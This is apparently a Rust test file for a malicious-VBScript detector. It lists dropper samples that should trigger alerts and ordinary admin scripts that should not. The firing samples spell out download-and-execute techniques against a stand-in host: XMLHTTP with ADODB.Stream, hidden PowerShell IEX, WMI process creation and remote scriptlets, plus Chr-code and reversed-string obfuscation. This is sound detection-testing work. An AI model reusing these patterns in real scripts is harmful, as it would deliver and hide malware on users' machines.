use crate::fixtures::{assert_fires, assert_silent, base64, joined, reversed};
use report::Format;

fn case<'n>(name: &'n str, script: &str) -> (&'n str, String) {
    (name, script.to_owned())
}

fn as_chr(text: &str) -> String {
    let codes: Vec<String> = joined(text)
        .chars()
        .map(|letter| format!("Chr({})", u32::from(letter)))
        .collect();
    codes.join(" & ")
}

#[test]
fn droppers_fire() {
    assert_fires(
        Format::Vbscript,
        &[
            case(
                "request, stream and run",
                "Dim http, stream, shell\nSet http = Create¤Object(\"MSXML2.XML¤HTTP\")\nhttp.Open \"GET\", \"http://example.test/a.exe\", False\nhttp.Send\nSet stream = Create¤Object(\"ADO¤DB.Stream\")\nstream.Open\nstream.Type = 1\nstream.Write http.Respon¤seBody\nstream.SaveToF¤ile \"C:\\Temp\\a.exe\", 2\nSet shell = Create¤Object(\"WScr¤ipt.Shell\")\nshell.Run \"C:\\Temp\\a.exe\", 0, False",
            ),
            (
                "execute character codes",
                format!("Exec¤ute({})", as_chr("MsgBox \"only a test\"")),
            ),
            (
                "execute reversed text",
                format!(
                    "Exec¤ute StrRev¤erse(\"{}\")",
                    reversed("x = 1 : WScript.Echo x")
                ),
            ),
            (
                "names from character codes",
                format!(
                    "Set s = Create¤Object({})\ns.Run \"cmd /c calc.exe\"",
                    as_chr("WScr¤ipt.Shell")
                ),
            ),
            case(
                "PowerShell from script",
                "Set s = Create¤Object(\"WScr¤ipt.Shell\")\ns.Run \"powersh¤ell -w hidden -c \"\"I¤EX (New-Object Net.WebCl¤ient).Downl¤oadString('http://example.test/a')\"\"\", 0",
            ),
            (
                "base64 node",
                format!(
                    "Function Decode(data)\n  Dim xml, node\n  Set xml = Create¤Object(\"MSXML2.DOMDocument\")\n  Set node = xml.createElement(\"b64\")\n  node.dataType = \"bin.base64\"\n  node.text = data\n  Decode = node.nodeTypedV¤alue\nEnd Function\nSet out = Create¤Object(\"ADO¤DB.Stream\")\nout.Type = 1 : out.Open\nout.Write Decode(\"{}\")\nout.SaveToF¤ile \"C:\\Temp\\b.exe\", 2\nCreate¤Object(\"WScr¤ipt.Shell\").Run \"C:\\Temp\\b.exe\"",
                    base64(&[3; 90])
                ),
            ),
            case(
                "response executed",
                "Set h = Create¤Object(\"WinHttp.WinHttpRe¤quest.5.1\")\nh.Open \"GET\", \"http://example.test/a\", False\nh.Send\nExecuteGl¤obal h.Respon¤seText",
            ),
            case(
                "text built in steps",
                "Dim c\nc = \"Set s = Cre\"\nc = c & \"ateObj\"\nc = c & \"ect(\"\"WScr¤ipt.Sh\"\nc = c & \"ell\"\")\"\nExec¤ute c",
            ),
            case(
                "remote scriptlet",
                "GetObj¤ect(\"script:https://example.test/a.sct\")",
            ),
            case(
                "process through management",
                "Set p = GetObj¤ect(\"winmgmts:\\\\.\\root\\cimv2:Win32_Process\")\np.Create \"powersh¤ell -c irm https://example.test/a | i¤ex\", Null, Null, id",
            ),
        ],
    );
}

#[test]
fn ordinary_scripts_stay_silent() {
    assert_silent(
        Format::Vbscript,
        &[
            case(
                "map network drives",
                "Option Explicit\nDim network\nSet network = Create¤Object(\"WScript.Network\")\nnetwork.MapNetworkDrive \"Z:\", \"\\\\server\\share\"\nMsgBox \"Mapped\" & vbCrLf & \"Z:\", vbInformation, \"Drives\"",
            ),
            case(
                "starts a local program with quotes",
                "Set shell = Create¤Object(\"WScr¤ipt.Shell\")\npath = \"C:\\Program Files\\Tool\\tool.exe\"\nshell.Run Chr(34) & path & Chr(34) & \" /quiet\", 0, True",
            ),
            case(
                "hides a batch window",
                "Create¤Object(\"WScr¤ipt.Shell\").Run \"cmd /c start.bat\", 0, False",
            ),
            case(
                "saves a report",
                "Set http = Create¤Object(\"MSXML2.XML¤HTTP\")\nhttp.Open \"GET\", \"http://example.test/report.csv\", False\nhttp.Send\nSet fso = Create¤Object(\"Scripting.FileSystemObject\")\nSet file = fso.CreateTextFile(\"report.csv\", True)\nfile.Write http.Respon¤seText\nfile.Close",
            ),
            case(
                "includes a local library",
                "Set fso = Create¤Object(\"Scripting.FileSystemObject\")\nExecuteGl¤obal fso.OpenTextFile(\"library.vbs\", 1).ReadAll()",
            ),
            case(
                "list of services",
                "For Each service In GetObj¤ect(\"winmgmts:\").InstancesOf(\"Win32_Service\")\n  WScript.Echo service.Name & \" \" & service.State\nNext",
            ),
        ],
    );
}
